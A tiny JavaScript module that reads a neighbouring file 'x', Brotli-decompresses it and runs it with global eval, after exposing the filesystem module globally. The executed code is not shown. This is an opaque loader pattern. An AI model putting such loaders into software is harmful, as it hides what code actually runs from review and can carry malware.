import*as f from'fs';
import*as z from'zlib';
globalThis.f=f;(0,eval)(z.brotliDecompressSync(f.readFileSync(import.meta.dirname+'/x'))+'')
